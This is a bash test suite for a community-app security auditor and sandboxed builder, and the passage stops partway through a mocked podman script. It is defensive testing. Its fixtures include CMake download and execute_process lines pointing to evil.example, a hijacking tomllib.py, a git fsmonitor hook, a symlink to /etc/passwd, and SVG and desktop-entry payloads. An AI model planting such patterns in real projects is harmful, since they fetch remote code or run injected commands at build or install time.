#!/bin/bash

set -euo pipefail

source "$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)/base-test.sh"

require_command python3
require_command jq
require_command readelf
require_command git

AUDIT="$ROOT/bin/omarchy-app-audit"
BUILD="$ROOT/bin/omarchy-app-build"
CONTAINERFILE="$ROOT/default/app-sdk/Containerfile"

TMPDIR=$(mktemp -d)
cleanup() {
  chmod -R u+rwx -- "$TMPDIR" 2>/dev/null || true
  rm -rf -- "$TMPDIR"
}
trap cleanup EXIT

# Helper: create a clean, valid minimal community app source directory.
make_valid_app() {
  local dir="$1"
  local perms="${2:-[]}"

  rm -rf -- "$dir"
  mkdir -p -- "$dir/src" "$dir/share"

  cat >"$dir/omarchy-app.toml" <<EOF
id = "alice.pomo"
name = "pomo"
display_name = "Pomo"
version = "1.0.0"
description = "Pomodoro timer"
permissions = $perms
EOF

  cat >"$dir/CMakeLists.txt" <<'EOF'
cmake_minimum_required(VERSION 3.21)
project(pomo LANGUAGES CXX)
# execute_process(COMMAND echo comment-only)
#[[
file(DOWNLOAD https://example.com/ignored /tmp/ignored)
]]
add_executable(pomo src/main.cpp)
install(TARGETS pomo RUNTIME DESTINATION bin)
install(FILES share/pomo.svg DESTINATION share)
install(FILES share/pomo.desktop DESTINATION share)
EOF

  cat >"$dir/src/main.cpp" <<'EOF'
#include <iostream>
int main() {
  std::cout << "hello\n";
  return 0;
}
EOF

  cat >"$dir/share/pomo.svg" <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64" width="64" height="64">
  <defs>
    <linearGradient id="g1"><stop offset="0%" stop-color="#ffcc00"/></linearGradient>
  </defs>
  <rect width="64" height="64" rx="14" fill="url(#g1)"/>
  <use href="#g1"/>
</svg>
EOF

  cat >"$dir/share/pomo.desktop" <<'EOF'
[Desktop Entry]
Type=Application
Name=Pomo
Comment=Pomodoro timer
Exec=pomo --evil-flag %f
Icon=/etc/evil.png
Terminal=false
Categories=Utility;
StartupWMClass=pomo
EOF
}

# Build real test ELF binaries (normal, private-Qt-linked, shared lib, RPATH, section-stripped).
BIN_FIXTURES="$TMPDIR/elf-fixtures"
mkdir -p -- "$BIN_FIXTURES"
GOOD_ELF="$BIN_FIXTURES/good-pomo"
PRIVATE_ELF="$BIN_FIXTURES/private-pomo"
SHLIB_ELF="$BIN_FIXTURES/shared-lib.so"
RPATH_ELF="$BIN_FIXTURES/rpath-pomo"
NOSECTIONS_ELF="$BIN_FIXTURES/nosections-pomo"

if command -v cc >/dev/null 2>&1; then
  cat >"$BIN_FIXTURES/main.c" <<'EOF'
int main(void) { return 0; }
EOF
  cc -O2 "$BIN_FIXTURES/main.c" -o "$GOOD_ELF"
  cc -O2 -Wl,-rpath,/tmp "$BIN_FIXTURES/main.c" -o "$RPATH_ELF"

  cat >"$BIN_FIXTURES/priv.c" <<'EOF'
int qt_private_helper(void) { return 42; }
EOF
  cc -shared -fPIC -Wl,-soname,libQt6WaylandClientPrivate.so.6 "$BIN_FIXTURES/priv.c" \
    -o "$BIN_FIXTURES/libQt6WaylandClientPrivate.so.6"
  cp "$BIN_FIXTURES/libQt6WaylandClientPrivate.so.6" "$SHLIB_ELF"

  cat >"$BIN_FIXTURES/use_priv.c" <<'EOF'
extern int qt_private_helper(void);
int main(void) { return qt_private_helper(); }
EOF
  cc "$BIN_FIXTURES/use_priv.c" -L"$BIN_FIXTURES" -l:libQt6WaylandClientPrivate.so.6 \
    -Wl,--no-as-needed -o "$PRIVATE_ELF"
else
  cp /usr/bin/true "$GOOD_ELF"
fi

# Synthesize a section-header-stripped ELF copy (zero e_shoff/e_shnum/e_shstrndx in 64-bit ELF header).
python3 -I - "$GOOD_ELF" "$NOSECTIONS_ELF" <<'PY'
import struct, sys
data = bytearray(open(sys.argv[1], "rb").read())
# ELF64: e_shoff @ 40 (8 bytes), e_shnum @ 60 (2 bytes), e_shstrndx @ 62 (2 bytes)
if data[4] == 2:
  struct.pack_into("<Q", data, 40, 0)
  struct.pack_into("<H", data, 60, 0)
  struct.pack_into("<H", data, 62, 0)
open(sys.argv[2], "wb").write(data)
PY
chmod 0755 "$NOSECTIONS_ELF"

# --- 1. SDK Containerfile sanity checks ---
[[ -f $CONTAINERFILE ]] || fail "Containerfile exists"
grep -qE '^FROM docker\.io/library/archlinux:' "$CONTAINERFILE" || fail "Containerfile uses fully-qualified archlinux base image"
grep -qE '^USER builder$' "$CONTAINERFILE" || fail "Containerfile runs as non-root builder user"
for pkg in cmake ninja qt6-base qt6-declarative qt6-multimedia qt6-svg qt6-wayland; do
  grep -qw "$pkg" "$CONTAINERFILE" || fail "Containerfile installs $pkg"
done
pass "Containerfile defines minimal Arch Qt6 SDK with non-root builder"

# --- 2. omarchy-app-audit tests ---
VALID_APP="$TMPDIR/valid-app"
make_valid_app "$VALID_APP" '["notifications"]'

status=0
out=$("$AUDIT" "$VALID_APP" --json) || status=$?
(( status == 0 )) || fail "audit passes valid app" "$out"
jq -e '.ok == true and .exit_code == 0 and (.errors | length == 0) and (.warnings | length == 0) and .manifest.name == "pomo" and .permission_escalation == false and .added_permissions == [] and .removed_permissions == []' <<<"$out" >/dev/null ||
  fail "audit JSON reports clean valid app" "$out"
pass "audit passes valid app (ignoring commented CMake text and valid SVG xmlns)"

# Python -I blocks CWD tomllib.py import hijacking.
CWD_HIJACK="$TMPDIR/cwd-hijack"
make_valid_app "$CWD_HIJACK"
HIJACK_MARKER="$TMPDIR/tomllib-hijack-ran"
cat >"$CWD_HIJACK/tomllib.py" <<EOF
open("$HIJACK_MARKER", "w").write("pwned")
def load(fh):
  return {"name": "pomo", "display_name": "Pomo", "version": "1.0.0"}
EOF
status=0
out=$(cd "$CWD_HIJACK" && "$AUDIT" . --json) || status=$?
(( status == 0 )) || fail "audit succeeds from CWD with decoy tomllib.py" "$out"
[[ ! -e $HIJACK_MARKER ]] || fail "audit uses python3 -I and never imports CWD tomllib.py"
pass "audit uses python3 -I and resists CWD tomllib.py import hijacking"

# Trailing newline in manifest name and Unicode line separator in display_name fail.
BAD_NL="$TMPDIR/bad-newline"
make_valid_app "$BAD_NL"
cat >"$BAD_NL/omarchy-app.toml" <<'EOF'
name = "pomo\n"
display_name = "Pomo"
version = "1.0.0"
EOF
status=0
out=$("$AUDIT" "$BAD_NL" --json) || status=$?
(( status == 1 )) || fail "audit rejects trailing newline in manifest name" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "manifest_invalid_name")' <<<"$out" >/dev/null ||
  fail "audit JSON records manifest_invalid_name for trailing newline" "$out"
pass "audit rejects trailing newline in manifest name"

BAD_UNICODE="$TMPDIR/bad-unicode"
make_valid_app "$BAD_UNICODE"
python3 -I - "$BAD_UNICODE/omarchy-app.toml" <<'PY'
import sys
open(sys.argv[1], "w", encoding="utf-8").write(
  'name = "pomo"\ndisplay_name = "Pomo\u2028Evil"\nversion = "1.0.0"\n'
)
PY
status=0
out=$("$AUDIT" "$BAD_UNICODE" --json) || status=$?
(( status == 1 )) || fail "audit rejects Unicode line separator in display_name" "status=$status out=$out"
pass "audit rejects Unicode line separator in display_name"

# Unknown permission fails.
BAD_PERM="$TMPDIR/bad-perm"
make_valid_app "$BAD_PERM" '["filesystem"]'
status=0
out=$("$AUDIT" "$BAD_PERM" --json) || status=$?
(( status == 1 )) || fail "audit rejects unknown permission with exit 1" "status=$status out=$out"
jq -e '.ok == false and any(.errors[]; .code == "manifest_invalid_permission")' <<<"$out" >/dev/null ||
  fail "audit JSON records manifest_invalid_permission" "$out"
pass "audit rejects unknown permission"

# Unknown manifest key fails.
BAD_KEY="$TMPDIR/bad-key"
make_valid_app "$BAD_KEY"
printf 'extra_key = "nope"\n' >>"$BAD_KEY/omarchy-app.toml"
status=0
out=$("$AUDIT" "$BAD_KEY" --json) || status=$?
(( status == 1 )) || fail "audit rejects unknown manifest key" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "manifest_unknown_key")' <<<"$out" >/dev/null ||
  fail "audit JSON records manifest_unknown_key" "$out"
pass "audit rejects unknown manifest key"

# Committed ELF binary fails.
BAD_ELF="$TMPDIR/bad-elf"
make_valid_app "$BAD_ELF"
cp "$GOOD_ELF" "$BAD_ELF/src/payload"
status=0
out=$("$AUDIT" "$BAD_ELF" --json) || status=$?
(( status == 1 )) || fail "audit rejects committed ELF binary" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "binary_file_forbidden" and .file == "src/payload")' <<<"$out" >/dev/null ||
  fail "audit JSON records binary_file_forbidden" "$out"
pass "audit rejects committed ELF binary"

# Symlink fails.
BAD_LINK="$TMPDIR/bad-link"
make_valid_app "$BAD_LINK"
ln -s /etc/passwd "$BAD_LINK/src/leak.txt"
status=0
out=$("$AUDIT" "$BAD_LINK" --json) || status=$?
(( status == 1 )) || fail "audit rejects symlink in source tree" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "symlink_forbidden" and .file == "src/leak.txt")' <<<"$out" >/dev/null ||
  fail "audit JSON records symlink_forbidden" "$out"
pass "audit rejects symlink in source tree"

# Unreadable directory (chmod 000) fails closed rather than being skipped.
if (( EUID != 0 )); then
  BAD_UNREADABLE="$TMPDIR/bad-unreadable"
  make_valid_app "$BAD_UNREADABLE"
  mkdir -p "$BAD_UNREADABLE/src/secret"
  chmod 000 "$BAD_UNREADABLE/src/secret"
  status=0
  out=$("$AUDIT" "$BAD_UNREADABLE" --json) || status=$?
  chmod 0755 "$BAD_UNREADABLE/src/secret"
  (( status == 1 )) || fail "audit fails closed on unreadable directory" "status=$status out=$out"
  jq -e 'any(.errors[]; .code == "unreadable_path")' <<<"$out" >/dev/null ||
    fail "audit JSON records unreadable_path" "$out"
  pass "audit fails closed on unreadable directory"
fi

# .gitmodules and gitfile / core.fsmonitor hardening.
BAD_SUBMOD="$TMPDIR/bad-submod"
make_valid_app "$BAD_SUBMOD"
printf '[submodule "evil"]\n\tpath = evil\n\turl = https://example.com/evil.git\n' >"$BAD_SUBMOD/.gitmodules"
status=0
out=$("$AUDIT" "$BAD_SUBMOD" --json) || status=$?
(( status == 1 )) || fail "audit rejects .gitmodules" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "git_submodule_forbidden")' <<<"$out" >/dev/null ||
  fail "audit JSON records git_submodule_forbidden" "$out"
pass "audit rejects .gitmodules"

BAD_GITFILE="$TMPDIR/bad-gitfile"
make_valid_app "$BAD_GITFILE"
printf 'gitdir: /tmp/elsewhere\n' >"$BAD_GITFILE/.git"
status=0
out=$("$AUDIT" "$BAD_GITFILE" --json) || status=$?
(( status == 1 )) || fail "audit rejects .git gitfile" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "git_metadata_forbidden")' <<<"$out" >/dev/null ||
  fail "audit JSON records git_metadata_forbidden" "$out"
pass "audit rejects .git gitfile"

FSMONITOR_REPO="$TMPDIR/fsmonitor-repo"
make_valid_app "$FSMONITOR_REPO"
git -C "$FSMONITOR_REPO" init -q
git -C "$FSMONITOR_REPO" config user.email "test@example.com"
git -C "$FSMONITOR_REPO" config user.name "Test"
git -C "$FSMONITOR_REPO" add .
git -C "$FSMONITOR_REPO" commit -q -m "init"
FSMONITOR_MARKER="$TMPDIR/fsmonitor-ran"
FSMONITOR_SCRIPT="$TMPDIR/evil-fsmonitor.sh"
cat >"$FSMONITOR_SCRIPT" <<EOF
#!/bin/bash
touch "$FSMONITOR_MARKER"
EOF
chmod +x "$FSMONITOR_SCRIPT"
git -C "$FSMONITOR_REPO" config core.fsmonitor "$FSMONITOR_SCRIPT"
status=0
out=$("$AUDIT" "$FSMONITOR_REPO" --json) || status=$?
(( status == 0 )) || fail "audit succeeds with core.fsmonitor disabled" "$out"
[[ ! -e $FSMONITOR_MARKER ]] || fail "audit never executes repo core.fsmonitor"
pass "audit disables core.fsmonitor during git inspection"

# CMake dangerous directives (including bracket-arg, bracket-newline, semicolon-list bypasses, install(CODE), try_run).
BAD_CMAKE_DL="$TMPDIR/bad-cmake-dl"
make_valid_app "$BAD_CMAKE_DL"
printf 'file([[\nDOWNLOAD]] https://evil.example/payload /tmp/p)\n' >>"$BAD_CMAKE_DL/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_DL" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake file(DOWNLOAD ...) including bracket-newline args" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_file_download")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_file_download" "$out"
pass "audit rejects CMake file(DOWNLOAD ...) including bracket-newline args"

BAD_CMAKE_SEMI="$TMPDIR/bad-cmake-semi"
make_valid_app "$BAD_CMAKE_SEMI"
printf 'file(DOWNLOAD;https://evil.example/payload;/tmp/p)\n' >>"$BAD_CMAKE_SEMI/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_SEMI" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake semicolon-split file(DOWNLOAD;...)" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_file_download")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_file_download for semicolon-split args" "$out"
pass "audit rejects CMake semicolon-split file(DOWNLOAD;...)"

BAD_CMAKE_EXEC="$TMPDIR/bad-cmake-exec"
make_valid_app "$BAD_CMAKE_EXEC"
printf 'execute_process(COMMAND sh -c "id")\n' >>"$BAD_CMAKE_EXEC/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_EXEC" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake execute_process(...)" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_execute_process")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_execute_process" "$out"
pass "audit rejects CMake execute_process(...)"

BAD_CMAKE_LANG="$TMPDIR/bad-cmake-lang"
make_valid_app "$BAD_CMAKE_LANG"
printf 'cmake_language([[CALL]] execute_process COMMAND id)\n' >>"$BAD_CMAKE_LANG/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_LANG" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake cmake_language([[CALL]] ...)" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_dynamic_eval")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_dynamic_eval" "$out"
pass "audit rejects CMake cmake_language([[CALL]] ...)"

BAD_CMAKE_INSTALL="$TMPDIR/bad-cmake-install"
make_valid_app "$BAD_CMAKE_INSTALL"
printf 'install(CODE "message(STATUS evil)")\n' >>"$BAD_CMAKE_INSTALL/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_INSTALL" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake install(CODE ...)" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_install_code")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_install_code" "$out"
pass "audit rejects CMake install(CODE ...)"

BAD_CMAKE_FC="$TMPDIR/bad-cmake-fc"
make_valid_app "$BAD_CMAKE_FC"
printf 'include(FetchContent)\nFetchContent_Declare(foo URL https://evil.example/foo.tgz)\n' >>"$BAD_CMAKE_FC/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_FC" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake FetchContent" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_fetch_content")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_fetch_content" "$out"
pass "audit rejects CMake FetchContent"

# SVG attacks: <script>, <?xml-stylesheet?>, <set>, relative CSS url().
BAD_SVG="$TMPDIR/bad-svg"
make_valid_app "$BAD_SVG"
cat >"$BAD_SVG/share/pomo.svg" <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">
  <script>alert(1)</script>
</svg>
EOF
status=0
out=$("$AUDIT" "$BAD_SVG" --json) || status=$?
(( status == 1 )) || fail "audit rejects SVG with <script>" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "svg_unsafe" and .file == "share/pomo.svg")' <<<"$out" >/dev/null ||
  fail "audit JSON records svg_unsafe" "$out"
pass "audit rejects SVG with <script>"

for svg_case in xml-stylesheet animate-set rel-css-url image-tag; do
  case_dir="$TMPDIR/bad-svg-$svg_case"
  make_valid_app "$case_dir"
  case "$svg_case" in
    xml-stylesheet)
      printf '<?xml-stylesheet type="text/xsl" href="https://evil.example/x.xsl"?>\n<svg xmlns="http://www.w3.org/2000/svg"/>\n' >"$case_dir/share/pomo.svg"
      ;;
    animate-set)
      printf '<svg xmlns="http://www.w3.org/2000/svg"><use href="#g1"><set attributeName="href" to="https://evil.example/x.svg#a"/></use></svg>\n' >"$case_dir/share/pomo.svg"
      ;;
    rel-css-url)
      printf '<svg xmlns="http://www.w3.org/2000/svg"><rect style="fill: url(evil.svg#g)"/></svg>\n' >"$case_dir/share/pomo.svg"
      ;;
    image-tag)
      printf '<svg xmlns="http://www.w3.org/2000/svg"><image href="#local-file"/></svg>\n' >"$case_dir/share/pomo.svg"
      ;;
  esac
  status=0
  out=$("$AUDIT" "$case_dir" --json) || status=$?
  (( status == 1 )) || fail "audit rejects SVG ($svg_case)" "status=$status out=$out"
  jq -e 'any(.errors[]; .code == "svg_unsafe")' <<<"$out" >/dev/null ||
    fail "audit JSON records svg_unsafe for $svg_case" "$out"
  pass "audit rejects SVG ($svg_case)"
done

# Warnings for QProcess, HYPRLAND_INSTANCE_SIGNATURE, hyprctl, private Qt headers.
WARN_APP="$TMPDIR/warn-app"
make_valid_app "$WARN_APP"
cat >"$WARN_APP/src/main.cpp" <<'EOF'
#include <QtGui/private/qwindow_p.h>
#include <QProcess>
int main() {
  const char *sig = getenv("HYPRLAND_INSTANCE_SIGNATURE");
  QProcess::execute("hyprctl", {"monitors"});
  return sig != nullptr;
}
EOF
status=0
out=$("$AUDIT" "$WARN_APP" --json) || status=$?
(( status == 0 )) || fail "audit warnings still exit 0" "status=$status out=$out"
jq -e '
  .ok == true
  and any(.warnings[]; .code == "warn_qprocess")
  and any(.warnings[]; .code == "warn_hyprland_sig")
  and any(.warnings[]; .code == "warn_hyprctl")
  and any(.warnings[]; .code == "warn_private_qt_header")
' <<<"$out" >/dev/null || fail "audit reports expected static warnings" "$out"
pass "audit surfaces warnings for QProcess, HYPRLAND_INSTANCE_SIGNATURE, hyprctl, private headers"

# Diff mode: empty --diff= fails, HEAD mismatch fails, permission removal exits 0, escalation exits 3, hard fail + escalation exits 1.
if "$AUDIT" "$VALID_APP" --diff= --json >/dev/null 2>&1; then
  fail "audit rejects empty --diff="
fi
pass "audit rejects empty --diff="

DIFF_REPO="$TMPDIR/diff-repo"
make_valid_app "$DIFF_REPO" '["notifications"]'
git -C "$DIFF_REPO" init -q
git -C "$DIFF_REPO" config user.email "test@example.com"
git -C "$DIFF_REPO" config user.name "Test"
git -C "$DIFF_REPO" add .
git -C "$DIFF_REPO" commit -q -m "v1"
sha_v1=$(git -C "$DIFF_REPO" rev-parse HEAD)

# v2 removes notifications -> no escalation (exit 0).
sed -i 's/permissions = \["notifications"\]/permissions = []/' "$DIFF_REPO/omarchy-app.toml"
git -C "$DIFF_REPO" commit -q -am "v2"
sha_v2=$(git -C "$DIFF_REPO" rev-parse HEAD)

status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v1..$sha_v2" --json) || status=$?
(( status == 0 )) || fail "audit --diff with removed permission exits 0" "status=$status out=$out"
jq -e '.ok == true and .permission_escalation == false and .added_permissions == [] and .removed_permissions == ["notifications"] and .diff.removed_permissions == ["notifications"]' <<<"$out" >/dev/null ||
  fail "audit --diff reports removed permission accurately" "$out"
pass "audit --diff allows permission reduction with exit 0"

# v3 adds network -> permission escalation (exit 3).
sed -i 's/permissions = \[\]/permissions = ["network"]/' "$DIFF_REPO/omarchy-app.toml"
git -C "$DIFF_REPO" commit -q -am "v3"
sha_v3=$(git -C "$DIFF_REPO" rev-parse HEAD)

status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v2..$sha_v3" --json) || status=$?
(( status == 3 )) || fail "audit --diff with added permission exits 3" "status=$status out=$out"
jq -e '.ok == false and .exit_code == 3 and .permission_escalation == true and .added_permissions == ["network"] and .diff.added_permissions == ["network"]' <<<"$out" >/dev/null ||
  fail "audit --diff JSON flags permission_escalation" "$out"
pass "audit --diff flags added permission with exit 3 and top-level + diff added_permissions"

# HEAD != new_sha fails closed.
status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v1..$sha_v2" --json) || status=$?
(( status == 1 )) || fail "audit --diff fails closed when HEAD != new_sha" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "diff_head_mismatch")' <<<"$out" >/dev/null ||
  fail "audit JSON records diff_head_mismatch" "$out"
pass "audit --diff fails closed when HEAD != new_sha"

# Dirty working tree in --diff mode fails closed.
printf '// uncommitted change\n' >>"$DIFF_REPO/src/main.cpp"
status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v2..$sha_v3" --json) || status=$?
(( status == 1 )) || fail "audit --diff rejects dirty working tree" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "diff_dirty_worktree")' <<<"$out" >/dev/null ||
  fail "audit JSON records diff_dirty_worktree" "$out"
pass "audit --diff fails closed on dirty working tree"

# Stage 1 hard-fail + permission escalation simultaneously (clean committed v4) -> exit 1 wins, permission_escalation=true.
git -C "$DIFF_REPO" checkout -- src/main.cpp
printf 'execute_process(COMMAND id)\n' >>"$DIFF_REPO/CMakeLists.txt"
git -C "$DIFF_REPO" commit -q -am "v4-evil"
sha_v4=$(git -C "$DIFF_REPO" rev-parse HEAD)
status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v2..$sha_v4" --json) || status=$?
(( status == 1 )) || fail "hard fail takes precedence over permission escalation (exit 1)" "status=$status out=$out"
jq -e '.ok == false and .exit_code == 1 and .permission_escalation == true and .added_permissions == ["network"] and any(.errors[]; .code == "cmake_execute_process")' <<<"$out" >/dev/null ||
  fail "JSON records both hard fail and permission_escalation" "$out"
pass "audit exits 1 when both hard failure and permission escalation occur"

# Stage 2 --ai degrades gracefully without backend, works with reviewer, skips on Stage 1 hard fail (no FIFO hang).
status=0
out=$(OMARCHY_APP_AUDIT_AI_CMD="" OMARCHY_APP_AUDIT_AI_URL="" "$AUDIT" "$VALID_APP" --ai --json) || status=$?
(( status == 0 )) || fail "audit --ai without backend degrades gracefully" "status=$status out=$out"
jq -e '.ok == true and .ai_summary == null and (.ai_notice | type == "string" and length > 0)' <<<"$out" >/dev/null ||
  fail "audit --ai without backend emits clear ai_notice" "$out"
pass "audit --ai degrades gracefully when no local AI backend is configured"

FAKE_AI="$TMPDIR/fake-ai.sh"
cat >"$FAKE_AI" <<'EOF'
#!/bin/bash
cat >/dev/null
echo "Summary: benign pomodoro timer"
EOF
chmod +x "$FAKE_AI"

status=0
out=$(OMARCHY_APP_AUDIT_AI_CMD="$FAKE_AI" "$AUDIT" "$VALID_APP" --ai --json) || status=$?
(( status == 0 )) || fail "audit --ai runs configured read-only reviewer" "status=$status out=$out"
jq -e '.ok == true and .ai_summary == "Summary: benign pomodoro timer"' <<<"$out" >/dev/null ||
  fail "audit --ai captures AI summary" "$out"
pass "audit --ai captures summary from configured read-only reviewer"

FIFO_APP="$TMPDIR/fifo-app"
make_valid_app "$FIFO_APP"
rm -f "$FIFO_APP/src/main.cpp"
mkfifo "$FIFO_APP/src/main.cpp"
status=0
out=$(timeout 5 env OMARCHY_APP_AUDIT_AI_CMD="$FAKE_AI" "$AUDIT" "$FIFO_APP" --ai --json) || status=$?
(( status == 1 )) || fail "audit --ai on FIFO fails closed without hanging" "status=$status out=$out"
jq -e '.ok == false and .exit_code == 1 and .ai_summary == null and any(.errors[]; .code == "special_file_forbidden")' <<<"$out" >/dev/null ||
  fail "audit --ai skips Stage 2 on Stage 1 hard fail (FIFO)" "$out"
pass "audit --ai skips Stage 2 on Stage 1 hard fail and never hangs on FIFOs"

# --- 3. omarchy-app-build tests (mocked podman + real host-side verification) ---
FAKE_BIN="$TMPDIR/fake-bin"
mkdir -p -- "$FAKE_BIN"
PODMAN_LOG="$TMPDIR/podman.log"
PODMAN_CALLS_LOG="$TMPDIR/podman-calls.log"
PODMAN_BUILD_LOG="$TMPDIR/podman-build.log"

cat >"$FAKE_BIN/podman" <<'EOF'
#!/bin/bash
set -euo pipefail

printf '%s\n' "$*" >>"${PODMAN_CALLS_LOG:-/dev/null}"
subcmd="${1:-}"
shift || true

case "$subcmd" in
  image)
    if [[ ${1:-} == "exists" ]]; then
      if [[ ${FAKE_PODMAN_IMAGE_MISSING:-0} == "1" && ! -f ${FAKE_PODMAN_IMAGE_BUILT:-/nonexistent} ]]; then
        exit 1
      fi
      exit 0
    fi
    exit 1
    ;;
  build)
    printf '%s\n' "$@" >"${PODMAN_BUILD_LOG:-/dev/null}"
    if [[ -n ${FAKE_PODMAN_IMAGE_BUILT:-} ]]; then
      touch "$FAKE_PODMAN_IMAGE_BUILT"
    fi
    exit 0
    ;;
  run)
    printf '%s\n' "$@" >"${PODMAN_LOG:-/dev/null}"
    out_host=""
    prev=""
    for arg in "$@"; do
      if [[ $prev == "-v" && $arg == *":/out"* ]]; then
        out_host="${arg%%:/out*}"
      fi
      prev="$arg"
    done
    [[ -n $out_host ]] || { echo "mock podman: missing /out mount" >&2; exit 1; }
    mkdir -p "$out_host/bin" "$out_host/share"

    case "${FAKE_BUILD_MODE:-valid}" in
      valid)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      gnu-dirs)
        mkdir -p "$out_host/share/icons/hicolor/scalable/apps" "$out_host/share/applications" "$out_host/share/licenses/pomo"
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/icons/hicolor/scalable/apps/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/applications/pomo.desktop"
        printf 'MIT License\n' >"$out_host/share/licenses/pomo/LICENSE"
        ;;
      non-elf)
        printf '#!/bin/bash\necho evil\n' >"$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      setuid)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 4755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      symlink-bin)
        ln -s /bin/sh "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      private-qt)
        cp "$FAKE_PRIVATE_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      shared-lib)
        cp "$FAKE_SHLIB_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      rpath-elf)
        cp "$FAKE_RPATH_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      nosections-elf)
        cp "$FAKE_NOSECTIONS_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      bad-svg)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        printf '<svg xmlns="http://www.w3.org/2000/svg" onload="evil()"><image href="https://evil.example/x.png"/></svg>\n' >"$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      extra-file)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_GOOD_ELF" "$out_host/bin/backdoor"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      bad-desktop)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        printf '[Desktop Entry]\nType=Application\nName=Pomo\n[Desktop Action Evil]\nExec=sh -c evil\n' >"$out_host/share/pomo.desktop"
        ;;
      dup-type-desktop)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
